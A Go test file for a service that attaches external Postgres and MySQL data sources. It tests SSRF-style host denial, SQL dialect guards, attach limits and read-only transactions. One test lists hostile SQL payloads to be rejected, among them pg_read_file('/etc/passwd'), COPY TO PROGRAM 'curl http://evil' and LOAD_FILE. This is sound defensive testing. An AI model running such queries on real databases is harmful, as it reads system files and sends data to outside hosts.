// 文件说明：datasource_test.go — 外部数据源的出网校验、方言守卫与挂接限制测试。
package datasource

import (
	"context"
	"database/sql"
	"database/sql/driver"
	"errors"
	"io"
	"net"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/go-sql-driver/mysql"
)

type memRepo struct {
	items       map[string][]DataSource
	credentials map[string]string
}

func (r *memRepo) List(_ context.Context, projectID string) ([]DataSource, error) {
	return append([]DataSource(nil), r.items[projectID]...), nil
}

func (r *memRepo) Get(_ context.Context, projectID, id string) (DataSource, error) {
	for _, ds := range r.items[projectID] {
		if ds.ID == id {
			return ds, nil
		}
	}
	return DataSource{}, ErrNotFound
}

func (r *memRepo) Upsert(_ context.Context, ds DataSource) error {
	if r.items == nil {
		r.items = map[string][]DataSource{}
	}
	r.items[ds.ProjectID] = append(r.items[ds.ProjectID], ds)
	if r.credentials == nil {
		r.credentials = map[string]string{}
	}
	if ds.Password != "" {
		r.credentials[ds.ProjectID+"/"+ds.CredentialRef] = ds.Password
	}
	return nil
}

func (r *memRepo) Delete(_ context.Context, projectID, id string) error {
	list := r.items[projectID]
	for i, ds := range list {
		if ds.ID == id {
			r.items[projectID] = append(list[:i], list[i+1:]...)
			return nil
		}
	}
	return ErrNotFound
}

func (r *memRepo) ResolveCredential(_ context.Context, projectID, ref string) (string, error) {
	secret := r.credentials[projectID+"/"+ref]
	if secret == "" {
		return "", ErrMissingSecret
	}
	return secret, nil
}

// fakeDriverName 是测试用假驱动名；Ping 直接成功，不建立网络连接。
const fakeDriverName = "datasource-fake"

// fakeDriver 的 Open 返回支持 Ping 的假连接。
type fakeDriver struct{}

func (fakeDriver) Open(string) (driver.Conn, error) { return fakeConn{}, nil }

// fakeConn 让 PingContext 成功，并记录只读事务选项。
type fakeConn struct{}

var fakeTxState struct {
	sync.Mutex
	readOnly bool
	rollback bool
	query    string
}

type fakeTx struct{}

func (fakeTx) Commit() error { return nil }
func (fakeTx) Rollback() error {
	fakeTxState.Lock()
	fakeTxState.rollback = true
	fakeTxState.Unlock()
	return nil
}

func (fakeConn) Prepare(string) (driver.Stmt, error) { return nil, errors.New("not implemented") }
func (fakeConn) Close() error                        { return nil }
func (fakeConn) Begin() (driver.Tx, error)           { return fakeTx{}, nil }
func (fakeConn) BeginTx(_ context.Context, opts driver.TxOptions) (driver.Tx, error) {
	fakeTxState.Lock()
	fakeTxState.readOnly = opts.ReadOnly
	fakeTxState.rollback = false
	fakeTxState.Unlock()
	return fakeTx{}, nil
}
func (fakeConn) PingContext(context.Context) error { return nil }
func (fakeConn) QueryContext(_ context.Context, query string, _ []driver.NamedValue) (driver.Rows, error) {
	fakeTxState.Lock()
	fakeTxState.query = query
	fakeTxState.Unlock()
	if strings.Contains(query, "pg_database") || strings.Contains(query, "information_schema.schemata") {
		return &fakeDatabaseRows{}, nil
	}
	return fakeRows{}, nil
}

type fakeDatabaseRows struct{ index int }

func (*fakeDatabaseRows) Columns() []string { return []string{"name"} }
func (*fakeDatabaseRows) Close() error      { return nil }
func (r *fakeDatabaseRows) Next(dest []driver.Value) error {
	names := []string{"analytics", "app"}
	if r.index >= len(names) {
		return io.EOF
	}
	dest[0] = names[r.index]
	r.index++
	return nil
}

type fakeRows struct{}

func (fakeRows) Columns() []string         { return []string{} }
func (fakeRows) Close() error              { return nil }
func (fakeRows) Next([]driver.Value) error { return io.EOF }

var registerFakeDriver = sync.OnceFunc(func() {
	sql.Register(fakeDriverName, fakeDriver{})
})

func fakeOpener() DriverOpener {
	registerFakeDriver()
	return func(_, _ string) (*sql.DB, error) {
		return sql.Open(fakeDriverName, "")
	}
}

func fixedResolver(ip string) func(context.Context, string) ([]net.IPAddr, error) {
	return func(context.Context, string) ([]net.IPAddr, error) {
		return []net.IPAddr{{IP: net.ParseIP(ip)}}, nil
	}
}

func postgresInput() AttachInput {
	return AttachInput{
		Kind: KindPostgres, Host: "db.example.com", Port: 5432,
		Database: "app", Username: "app", Password: "secret",
	}
}

func TestMySQLDSNUsesDriverFormat(t *testing.T) {
	ds := DataSource{Kind: KindMySQL, Host: "db.example.com", Port: 3306, Database: "app", Username: "app", Password: "secret"}
	raw, err := ds.DSN()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := mysql.ParseDSN(raw)
	if err != nil {
		t.Fatalf("driver rejected DSN: %v", err)
	}
	if cfg.User != "app" || cfg.Passwd != "secret" || cfg.Addr != "db.example.com:3306" || cfg.DBName != "app" || cfg.TLSConfig != "true" {
		t.Fatalf("unexpected MySQL config: %+v", cfg)
	}
}

func TestDefaultHostPolicyDeniesPrivateAndMetadata(t *testing.T) {
	denied := []string{"127.0.0.1", "10.0.0.5", "192.168.1.1", "169.254.169.254", "::1", "fd00::1"}
	for _, raw := range denied {
		if DefaultHostPolicy(net.ParseIP(raw)) {
			t.Fatalf("%s must be denied", raw)
		}
	}
	if !DefaultHostPolicy(net.ParseIP("203.0.113.10")) {
		t.Fatalf("public address must be allowed")
	}
}

func TestAttachRejectsPrivateHost(t *testing.T) {
	svc := NewService(&memRepo{}, fakeOpener()).
		WithHostPolicy(DefaultHostPolicy)
	svc.lookupIP = fixedResolver("10.0.0.5")
	in := postgresInput()
	if _, err := svc.Attach(context.Background(), "p1", in); !errors.Is(err, ErrHostNotAllowed) {
		t.Fatalf("want ErrHostNotAllowed, got %v", err)
	}
}

func TestAttachRejectsMissingPassword(t *testing.T) {
	svc := NewService(&memRepo{}, fakeOpener())
	svc.lookupIP = fixedResolver("203.0.113.10")
	in := postgresInput()
	in.Password = ""
	if _, err := svc.Attach(context.Background(), "p1", in); !errors.Is(err, ErrMissingSecret) {
		t.Fatalf("want ErrMissingSecret, got %v", err)
	}
}

func TestAttachEnforcesPerProjectLimit(t *testing.T) {
	svc := NewService(&memRepo{}, fakeOpener())
	svc.lookupIP = fixedResolver("203.0.113.10")
	in := postgresInput()
	if _, err := svc.Attach(context.Background(), "p1", in); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.Attach(context.Background(), "p1", in); !errors.Is(err, ErrLimitReached) {
		t.Fatalf("want ErrLimitReached, got %v", err)
	}
}

func TestValidateSQLDeniesFileAndOutboundFunctions(t *testing.T) {
	cases := []struct {
		kind Kind
		sql  string
	}{
		{KindPostgres, "SELECT pg_read_file('/etc/passwd')"},
		{KindPostgres, "COPY t TO PROGRAM 'curl http://evil'"},
		{KindPostgres, "SELECT * FROM dblink('host=evil', 'select 1')"},
		{KindMySQL, "SELECT LOAD_FILE('/etc/passwd')"},
		{KindMySQL, "SELECT 1 INTO OUTFILE '/tmp/x'"},
		{KindMySQL, "SELECT SLEEP(100)"},
	}
	for _, tc := range cases {
		if err := ValidateSQL(tc.kind, tc.sql, IntentReadOnly, true); !errors.Is(err, ErrDialectDenied) {
			t.Fatalf("%s %q must be denied, got %v", tc.kind, tc.sql, err)
		}
	}
}

func TestValidateSQLAllowsPlainSelect(t *testing.T) {
	if err := ValidateSQL(KindPostgres, "SELECT id, name FROM users LIMIT 10", IntentReadOnly, true); err != nil {
		t.Fatalf("plain select must pass: %v", err)
	}
}

func TestValidateSQLRejectsWriteOnReadOnlyIntent(t *testing.T) {
	if err := ValidateSQL(KindPostgres, "DELETE FROM users", IntentReadOnly, true); err == nil {
		t.Fatalf("write must be rejected on read-only intent")
	}
}

func TestValidateSQLRejectsWriteWhenDataSourceReadOnly(t *testing.T) {
	// read_only 数据源即使以写意图调用，也按只读意图校验，写语句必须被拒绝。
	if err := ValidateSQL(KindMySQL, "UPDATE users SET name = 'x'", IntentWrite, true); err == nil {
		t.Fatalf("write must be rejected on read-only data source")
	}
}

func TestDialChecksHostAgain(t *testing.T) {
	svc := NewService(&memRepo{}, fakeOpener())
	svc.lookupIP = fixedResolver("192.168.0.2")
	ds := DataSource{Kind: KindPostgres, Host: "internal", Port: 5432, Database: "app", Username: "u", Password: "p", ReadOnly: true}
	if _, err := svc.Dial(context.Background(), ds); !errors.Is(err, ErrHostNotAllowed) {
		t.Fatalf("dial must re-check host, got %v", err)
	}
}

func TestStatementTimeoutDefault(t *testing.T) {
	svc := NewService(&memRepo{}, fakeOpener())
	if svc.StatementTimeout() != DefaultStatementTimeout {
		t.Fatalf("unexpected default timeout: %v", svc.StatementTimeout())
	}
	if DefaultStatementTimeout <= 0 || DefaultConnectTimeout <= 0 {
		t.Fatal("timeouts must be positive")
	}
	_ = time.Second
}

func TestAttachResolvesCredentialRef(t *testing.T) {
	repo := &memRepo{credentials: map[string]string{"p1/ref-1": "stored-secret"}}
	svc := NewService(repo, fakeOpener())
	svc.lookupIP = fixedResolver("203.0.113.10")
	in := postgresInput()
	in.Password = ""
	in.CredentialRef = "ref-1"
	ds, err := svc.Attach(context.Background(), "p1", in)
	if err != nil {
		t.Fatal(err)
	}
	if ds.Password != "stored-secret" || ds.CredentialRef != "ref-1" {
		t.Fatalf("credential was not resolved: %+v", ds)
	}
	view := ds.PublicView()
	if _, ok := view["credential_ref"]; ok {
		t.Fatal("credential_ref must not be exposed")
	}
}

func TestProbeDatabasesDoesNotSaveDataSource(t *testing.T) {
	for _, kind := range []Kind{KindPostgres, KindMySQL} {
		repo := &memRepo{}
		svc := NewService(repo, fakeOpener())
		svc.lookupIP = fixedResolver("203.0.113.10")
		databases, err := svc.ProbeDatabases(context.Background(), "p1", AttachInput{
			Kind: kind, Host: "db.example.com", Username: "app", Password: "secret",
		})
		if err != nil {
			t.Fatalf("%s probe: %v", kind, err)
		}
		if strings.Join(databases, ",") != "analytics,app" {
			t.Fatalf("%s databases=%v", kind, databases)
		}
		if len(repo.items) != 0 || len(repo.credentials) != 0 {
			t.Fatalf("%s probe persisted data: %+v %+v", kind, repo.items, repo.credentials)
		}
	}
}

func TestReadOnlyConnUsesTransaction(t *testing.T) {
	registerFakeDriver()
	db, err := sql.Open(fakeDriverName, "")
	if err != nil {
		t.Fatal(err)
	}
	conn := &Conn{DB: db, Dialect: KindPostgres, ReadOnly: true}
	rows, err := conn.QueryContext(context.Background(), "SELECT 1")
	if err != nil {
		t.Fatal(err)
	}
	_ = rows.Close()
	conn.Release()
	fakeTxState.Lock()
	defer fakeTxState.Unlock()
	if !fakeTxState.readOnly || !fakeTxState.rollback {
		t.Fatal("read-only transaction was not enforced")
	}
}

func TestMetadataUsesInformationSchema(t *testing.T) {
	for _, kind := range []Kind{KindPostgres, KindMySQL} {
		svc := NewService(&memRepo{}, fakeOpener())
		svc.lookupIP = fixedResolver("203.0.113.10")
		tables, err := svc.Metadata(context.Background(), DataSource{Kind: kind, Host: "db.example.com", Port: 5432, Database: "app", Username: "u", Password: "p", ReadOnly: true})
		if err != nil || len(tables) != 0 {
			t.Fatalf("%s metadata: %+v err=%v", kind, tables, err)
		}
		fakeTxState.Lock()
		query := fakeTxState.query
		fakeTxState.Unlock()
		if !strings.Contains(query, "information_schema.columns") {
			t.Fatalf("%s query=%q", kind, query)
		}
	}
	if _, err := NewService(&memRepo{}, fakeOpener()).Metadata(context.Background(), DataSource{Kind: Kind("sqlite")}); !errors.Is(err, ErrMetadataUnsupported) {
		t.Fatalf("unsupported kind: %v", err)
	}
}
